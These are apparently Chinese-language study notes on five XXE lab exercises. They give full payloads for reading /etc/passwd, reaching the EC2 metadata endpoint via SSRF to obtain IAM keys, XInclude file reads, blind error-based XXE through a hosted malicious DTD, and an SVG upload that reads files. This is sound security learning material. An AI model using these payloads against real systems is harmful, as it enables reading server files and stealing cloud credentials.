# XML external entity (XXE) injection【允许自定义实体，可以访问外部资源】
## 关卡一：Exploiting XXE using external entities to retrieve files
**目标**：注入一个 XML 外部实体，读取 `/etc/passwd` 文件的内容。
**攻击payload**:<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
**原理**：1.抓包找到这样的XML格式
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
          2.将payload写进去：
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
        3.DOCTYPE:强制插入规则；ENTITY xxe：定义变量名字叫xxe；SYSTEM：变量值在system；地址为"file:///etc/passwd"
        4.<productId>&xxe;</productId>放到这里
        
## 总结：在别人的地盘（服务器），强行撑开领域（注入DTD，<!DOCTYPE test []>），在领域里制定我的规则（定义<!ENTITY xxe SYSTEM "file:///etc/passwd"> ），
领域覆盖了它原本的地盘，接管了他的人民，规定必须遵循我的规则，洗脑听我的命令（ <productId>&xxe;</productId>）

## 关卡二：Exploiting XXE to perform SSRF attacks
**目标**：从 EC2 元数据接口拿到服务器的 IAM 秘密访问密钥
**攻击payload**：<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
**原理**：1.抓包
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>【注入payload】http://169.254.169.254/靶场提供地址
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
2.查看返回,第一次返回字段latest，将其拼到地址后面，"http://169.254.169.254/latest"
3.再次发送，将字段一次次拼到地址后面，直到返回密钥，地址最后为http://169.254.169.254/latest/meta-data/iam/security-credentials/admin

## 总结：一层层深入，直到拿到密钥，利用 XXE 漏洞发起 SSRF 攻击

## 关卡三：Exploiting XInclude to retrieve files【利用XInclude】
**目标**：拿到/etc/passwd目录下内容
**攻击payload**：<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
**原理**：1.'<foo></foo>'XML中自定义标签，用来包炸弹
          2.xmlns:xi="http://www.w3.org/2001/XInclude：给解析器看的，我要使用Xinclude
          3.<xi:include parse="text" href="file:///etc/passwd"/>：起爆器
            parse="text"按照文件处理
            href="file:///etc/passwd"目标地址

## 关卡四：Exploiting blind XXE to retrieve data via error messages
**目标**：拿到/etc/passwd文件里内内容
**攻击payload**:
     1.恶意DTD（放在 exploit server）
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
%eval;
%exfil;
     2.BP抓包填入这一行
<!ENTITY % file SYSTEM "file:///etc/passwd">
**原理**：1.<!ENTITY % file SYSTEM "file:///etc/passwd">
              `% file`：**参数实体**，DTD 专用，只能在 DTD 内部展开，写法必须带 `%`
              SYSTEM去加载外部资源
              `file:///etc/passwd`：读取靶场服务器本地这个文件
          2.<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
              `% eval`：又一个参数实体，里面包了一段新的实体定义。
             `&#x25;`：是 `%` 的十六进制转义字符。
             如果直接写 `%`，XML 解析器会在解析这一行的时候立刻尝试展开，直接语法报错；转义之后，这个 `%` 先被当成普通字符，等到后面执行 `%eval;` 的时候才会变成参数实体标记。
          3.%eval;展开实体
          4.%exfil;动态执行，外带数据

## 关卡五：Exploiting XXE via image file upload
**目标**：拿到/etc/hostname文件内容
**攻击payload**:
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" >
]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
<text font-size="16" x="0" y="16">&xxe;</text>
</svg>
**原理**：1.将payload伪装成一个.svg文件上传，伪装成图片
          2.<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" >]>定义外部实体，读取服务器本地文件
          3.<svg>图片标签
          4.xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1"告诉服务器我要用这个Xinclude
          5.<text font-size="16" x="0" y="16">&xxe;</text>文字大小以及将文件内容渲染到svg
          
